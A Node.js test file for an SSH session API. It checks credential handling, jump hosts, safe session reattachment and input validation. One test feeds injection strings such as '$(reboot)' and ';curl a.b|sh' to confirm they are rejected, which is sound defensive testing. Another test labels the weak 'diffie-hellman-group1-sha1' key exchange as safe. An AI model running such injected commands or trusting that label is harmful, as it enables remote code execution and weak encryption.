const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const test = require("node:test");

const { AppError, sendAppError } = require("../core/errors");
const { registerSshRoutes } = require("./ssh");

function setup({ lookupVaultPassword = async () => "secret", seed = {} } = {}) {
  const routes = new Map();
  const app = {
    get(route, ...handlers) { routes.set(`GET ${route}`, handlers.at(-1)); },
    post(route, ...handlers) { routes.set(`POST ${route}`, handlers.at(-1)); },
  };
  const httpServer = new EventEmitter();
  const clients = [];
  class FakeSSHClient extends EventEmitter {
    constructor() { super(); clients.push(this); }
    connect(options) { this.options = options; queueMicrotask(() => this.emit("ready")); }
    shell(_options, callback) {
      const stream = new EventEmitter();
      stream.stderr = new EventEmitter();
      stream.write = (value) => { stream.written = (stream.written || "") + value; };
      stream.end = () => { stream.ended = true; };
      stream.setWindow = () => {};
      this.stream = stream;
      callback(null, stream);
    }
    forwardOut(_sourceHost, _sourcePort, _targetHost, _targetPort, callback) {
      this.forwarded = { targetHost: _targetHost, targetPort: _targetPort };
      callback(null, new EventEmitter());
    }
    end() { this.ended = true; }
  }
  const serverDir = fs.mkdtempSync(path.join(os.tmpdir(), "lintaya-ssh-"));
  const runtime = registerSshRoutes({
    app, httpServer, requireAuth(_req, _res, next) { next(); },
    kvGet(key) { return Object.hasOwn(seed, key) ? { value: seed[key] } : null; }, log: { info() {} }, token: "test-token", serverDir,
    SSHClient: FakeSSHClient, lookupVaultPassword, AppError, sendAppError,
  });
  const invoke = (method, route, body = {}) => new Promise((resolve, reject) => {
    const handler = routes.get(`${method} ${route}`);
    assert.ok(handler, `Missing ${method} ${route}`);
    const res = {
      statusCode: 200,
      status(code) { this.statusCode = code; return this; },
      json(payload) { resolve({ status: this.statusCode, body: payload }); return this; },
    };
    Promise.resolve(handler({ body, params: {} }, res)).catch(reject);
  });
  return { clients, httpServer, invoke, routes, serverDir, ...runtime };
}

test("SSH session validates an IP before opening a connection", async (t) => {
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session");
  assert.equal(result.status, 400);
  assert.equal(result.body.code, "BAD_REQUEST");
  assert.equal(result.body.detail, "ip required");
  assert.equal(harness.clients.length, 0);
});

test("SSH session opens an interactive terminal with the shared safe algorithms", async (t) => {
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "ops", vaultItemId: "vault-1" });
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(result.status, 200);
  assert.equal(result.body.reattach, false);
  assert.equal(harness.clients.length, 1);
  assert.equal(harness.clients[0].options.host, "10.0.0.4");
  assert.equal(harness.clients[0].options.username, "ops");
  assert.ok(harness.clients[0].options.algorithms.kex.includes("diffie-hellman-group1-sha1"));
  assert.equal(harness.clients[0].stream.listenerCount("data"), 1);
  assert.equal(harness.httpServer.listenerCount("upgrade"), 1);
});

test("SSH terminal upgrade destroys invalid targets, paths, and tokens", (t) => {
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const upgrade = harness.httpServer.listeners("upgrade")[0];
  for (const req of [
    { url: "//" },
    { url: "/not-ssh?token=test-token" },
    { url: "/api/ssh/terminal?token=wrong-token" },
  ]) {
    const socket = { destroyed: false, destroy() { this.destroyed = true; } };
    assert.doesNotThrow(() => upgrade(req, socket, Buffer.alloc(0)));
    assert.equal(socket.destroyed, true);
  }
});

test("SSH log route registration keeps a traversal-safe filename endpoint", async (t) => {
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const handler = harness.routes.get("GET /api/ssh/logs/:filename");
  const result = await new Promise((resolve) => {
    handler({ params: { filename: "../../outside.log" } }, {
      statusCode: 200,
      status(code) { this.statusCode = code; return this; },
      json(payload) { resolve({ status: this.statusCode, body: payload }); return this; },
    });
  });
  assert.equal(result.status, 404);
  assert.equal(result.body.code, "NOT_FOUND");
});

test("a locked Vault fails before creating an SSH client", async (t) => {
  const error = Object.assign(new Error("vault-locked"), { code: "vault-locked" });
  const harness = setup({ lookupVaultPassword: async () => { throw error; } });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", vaultItemId: "vault-1" });
  assert.equal(result.status, 401);
  assert.equal(result.body.code, "UNAUTHORIZED");
  assert.equal(harness.clients.length, 0);
});

test("a VM vault mapping supplies credential, user, port and jump host", async (t) => {
  const requestedItems = [];
  const harness = setup({
    lookupVaultPassword: async (id) => { requestedItems.push(id); return `${id}-secret`; },
    seed: {
      "vm-vault-map": {
        "vm-1": {
          vaultItemId: "target-vault",
          sshUser: "operator",
          sshPort: 2222,
          jump: { host: "bastion.example.test", port: 2200, user: "jump-user", vaultItemId: "jump-vault" },
        },
      },
    },
  });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", vmId: "vm-1" });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(result.status, 200);
  assert.deepEqual(requestedItems, ["target-vault", "jump-vault"]);
  assert.equal(harness.clients.length, 2);
  assert.equal(harness.clients[1].options.host, "bastion.example.test");
  assert.equal(harness.clients[1].options.username, "jump-user");
  assert.deepEqual(harness.clients[1].forwarded, { targetHost: "10.0.0.4", targetPort: 2222 });
  assert.equal(harness.clients[0].options.username, "operator");
  assert.equal(harness.clients[0].options.sock instanceof EventEmitter, true);
});

// Reattach used to be keyed on (ip, username) alone and ran before any
// credential was resolved, so a request carrying neither a password nor a
// vaultItemId — with the vault locked — was handed a shell somebody else had
// authenticated.
test("an uncredentialed request is never handed somebody else's live session", async (t) => {
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const opened = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root", vaultItemId: "vault-1" });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(opened.body.reattach, false);

  const stolen = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root" });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(stolen.body.reattach, false, "discovery must not reattach without a credential");
  assert.notEqual(stolen.body.sessionId, opened.body.sessionId);
});

test("a wrong credential does not reattach to a live session", async (t) => {
  const harness = setup({ lookupVaultPassword: async (id) => `${id}-secret` });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const opened = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root", vaultItemId: "vault-1" });
  await new Promise(resolve => setImmediate(resolve));

  const wrong = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root", vaultItemId: "vault-2" });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(wrong.body.reattach, false);
  assert.notEqual(wrong.body.sessionId, opened.body.sessionId);
});

test("the same credential, or the session id itself, still reattaches", async (t) => {
  const harness = setup({ lookupVaultPassword: async (id) => `${id}-secret` });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const opened = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root", vaultItemId: "vault-1" });
  await new Promise(resolve => setImmediate(resolve));

  const byCredential = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", username: "root", vaultItemId: "vault-1" });
  assert.equal(byCredential.body.reattach, true);
  assert.equal(byCredential.body.sessionId, opened.body.sessionId);

  // Holding the id is the capability, so this path works with the vault locked.
  const locked = setup({ lookupVaultPassword: async () => { throw Object.assign(new Error("locked"), { code: "vault-locked" }); } });
  t.after(() => fs.rmSync(locked.serverDir, { recursive: true, force: true }));
  const direct = await locked.invoke("POST", "/api/ssh/session", { ip: "10.0.0.9", username: "root", password: "typed" });
  await new Promise(resolve => setImmediate(resolve));
  const byId = await locked.invoke("POST", "/api/ssh/session", { ip: "10.0.0.9", username: "root", sessionId: direct.body.sessionId });
  assert.equal(byId.body.reattach, true);
  assert.equal(byId.body.sessionId, direct.body.sessionId);
});

test("SSH session rejects invalid container ids before vault lookup or SSH", async (t) => {
  let vaultLookups = 0;
  const harness = setup({ lookupVaultPassword: async () => { vaultLookups++; return "secret"; } });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const invalidIds = [
    "$(reboot)", "`id`", ";curl a.b|sh", "abc", "abcdef123456\nid", "abcdef123456 ",
    "a".repeat(65), "", null, [], 123,
  ];
  for (const containerId of invalidIds) {
    const result = await harness.invoke("POST", "/api/ssh/session", {
      ip: "10.0.0.4", vaultItemId: "vault-1", containerId,
    });
    assert.equal(result.status, 400, `expected ${JSON.stringify(containerId)} to be rejected`);
    assert.equal(result.body.detail, "containerId is invalid.");
  }
  assert.equal(harness.clients.length, 0);
  assert.equal(vaultLookups, 0);
});

test("SSH session rejects the legacy execCommand field before creating a client", async (t) => {
  let vaultLookups = 0;
  const harness = setup({ lookupVaultPassword: async () => { vaultLookups++; return "secret"; } });
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session", {
    ip: "10.0.0.4", vaultItemId: "vault-1", execCommand: "echo unsafe",
  });
  assert.equal(result.status, 400);
  assert.equal(result.body.detail, "execCommand is no longer accepted; send containerId instead.");
  assert.equal(harness.clients.length, 0);
  assert.equal(vaultLookups, 0);
});

test("SSH session builds the expected docker command for valid container ids", async (t) => {
  t.mock.timers.enable({ apis: ["setTimeout"] });
  for (const containerId of ["abcdef123456", "a".repeat(64)]) {
    const harness = setup();
    t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
    const result = await harness.invoke("POST", "/api/ssh/session", {
      ip: "10.0.0.4", password: "secret", containerId,
    });
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(result.status, 200);
    assert.equal(harness.clients.length, 1);
    t.mock.timers.tick(1000);
    assert.equal(harness.clients[0].stream.written,
      `docker exec -it ${containerId} sh 2>/dev/null || docker exec -it ${containerId} bash\n`);
  }
});

test("SSH session without a container id writes nothing to the shell", async (t) => {
  t.mock.timers.enable({ apis: ["setTimeout"] });
  const harness = setup();
  t.after(() => fs.rmSync(harness.serverDir, { recursive: true, force: true }));
  const result = await harness.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", password: "secret" });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(result.status, 200);
  t.mock.timers.tick(1000);
  assert.equal(harness.clients[0].stream.written || "", "");
});

test("typed jump credentials take precedence and stay separate from target credentials", async (t) => {
  let lookups = 0;
  const h = setup({ lookupVaultPassword: async () => { lookups++; throw new Error("unexpected vault lookup"); } });
  t.after(() => fs.rmSync(h.serverDir, { recursive: true, force: true }));
  await h.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", password: "target-secret", jump: { host: "bastion.example.test", user: "jump-user", vaultItemId: "jump-vault", password: "jump-secret" } });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(lookups, 0);
  assert.equal(h.clients[1].options.password, "jump-secret");
  let targetAuth;
  h.clients[0].options.authHandler(["password"], false, auth => { targetAuth = auth; });
  assert.equal(targetAuth.password, "target-secret");
  for (const file of fs.readdirSync(h.logsDir)) {
    const contents = fs.readFileSync(path.join(h.logsDir, file), "utf8");
    assert.ok(!contents.includes("target-secret") && !contents.includes("jump-secret"));
  }
  const entry = [...h.sshPool.values()][0];
  assert.equal(entry.password, undefined);
  assert.equal(entry.jumpPassword, undefined);
  assert.ok(Buffer.isBuffer(entry.jumpCredentialFingerprint));
});

test("discovery and explicit reattach distinguish every hop route and jump credential", async (t) => {
  const h = setup();
  t.after(() => fs.rmSync(h.serverDir, { recursive: true, force: true }));
  const base = { ip: "10.0.0.4", username: "operator", port: 22, password: "target-secret", jump: { host: "bastion.example.test", user: "jump-user", port: 22, password: "jump-secret" } };
  const opened = await h.invoke("POST", "/api/ssh/session", base);
  await new Promise(resolve => setImmediate(resolve));
  const same = await h.invoke("POST", "/api/ssh/session", base);
  assert.equal(same.body.sessionId, opened.body.sessionId);
  assert.equal(same.body.reattach, true);
  const variants = [
    { ...base, jump: { ...base.jump, host: "10.0.0.2" } },
    { ...base, jump: { ...base.jump, port: 2222 } },
    { ...base, jump: { ...base.jump, user: "other-user" } },
    { ...base, port: 2222 },
    { ...base, jump: { ...base.jump, password: "other-jump-secret" } },
    { ...base, jump: null },
  ];
  for (const variant of variants) {
    const result = await h.invoke("POST", "/api/ssh/session", variant);
    assert.equal(result.body.reattach, false);
    assert.notEqual(result.body.sessionId, opened.body.sessionId);
    await new Promise(resolve => setImmediate(resolve));
  }
  for (const variant of variants.filter(v => v.jump?.password !== "other-jump-secret")) {
    // Each route already has its own live session; supplying another route's id
    // must not select the original session even when discovery can find its own.
    const result = await h.invoke("POST", "/api/ssh/session", { ...variant, sessionId: opened.body.sessionId });
    assert.notEqual(result.body.sessionId, opened.body.sessionId);
  }
});

test("jump session id reattaches with locked vault and without resending either password", async (t) => {
  let lookups = 0;
  const h = setup({ lookupVaultPassword: async () => { lookups++; throw Object.assign(new Error("locked"), { code: "vault-locked" }); } });
  t.after(() => fs.rmSync(h.serverDir, { recursive: true, force: true }));
  const jump = { host: "bastion.example.test", user: "jump-user", port: 2222, vaultItemId: "jump-vault" };
  const base = { ip: "10.0.0.4", username: "operator", port: 2200, vaultItemId: "target-vault", jump };
  const opened = await h.invoke("POST", "/api/ssh/session", { ...base, password: "target-secret", jump: { ...jump, password: "jump-secret" } });
  await new Promise(resolve => setImmediate(resolve));
  const result = await h.invoke("POST", "/api/ssh/session", { ...base, sessionId: opened.body.sessionId });
  assert.equal(result.body.reattach, true);
  assert.equal(result.body.sessionId, opened.body.sessionId);
  assert.equal(lookups, 0);
  assert.equal(h.clients.length, 2);
});

for (const hop of ["jump", "target"]) {
  test(`early ${hop} authentication errors reach WebSocket with hop and are removed`, async (t) => {
    const h = setup();
    t.after(() => fs.rmSync(h.serverDir, { recursive: true, force: true }));
    const result = await h.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", password: "target-secret", jump: { host: "bastion.example.test", password: "jump-secret" } });
    await new Promise(resolve => setImmediate(resolve));
    h.clients[hop === "jump" ? 1 : 0].emit("error", new Error("Authentication failed"));
    assert.equal(h.sshPool.get(result.body.sessionId).authTarget, hop);
    const messages = [];
    const ws = new EventEmitter();
    ws.readyState = 1;
    ws.send = value => messages.push(JSON.parse(value));
    ws.close = () => { ws.closed = true; };
    h.wss.emit("connection", ws, { url: `/api/ssh/terminal?sessionId=${result.body.sessionId}` });
    assert.equal(messages[0].type, "error");
    assert.equal(messages[0].authTarget, hop);
    assert.equal(ws.closed, true);
    assert.equal(h.sshPool.size, 0);
  });
}

test("unclaimed early authentication error expires without leaking a pool entry", async (t) => {
  t.mock.timers.enable({ apis: ["setTimeout"] });
  const h = setup();
  t.after(() => fs.rmSync(h.serverDir, { recursive: true, force: true }));
  const result = await h.invoke("POST", "/api/ssh/session", { ip: "10.0.0.4", password: "target-secret" });
  await new Promise(resolve => setImmediate(resolve));
  h.clients[0].emit("error", new Error("Authentication failed"));
  assert.ok(h.sshPool.has(result.body.sessionId));
  t.mock.timers.tick(30000);
  assert.equal(h.sshPool.size, 0);
});
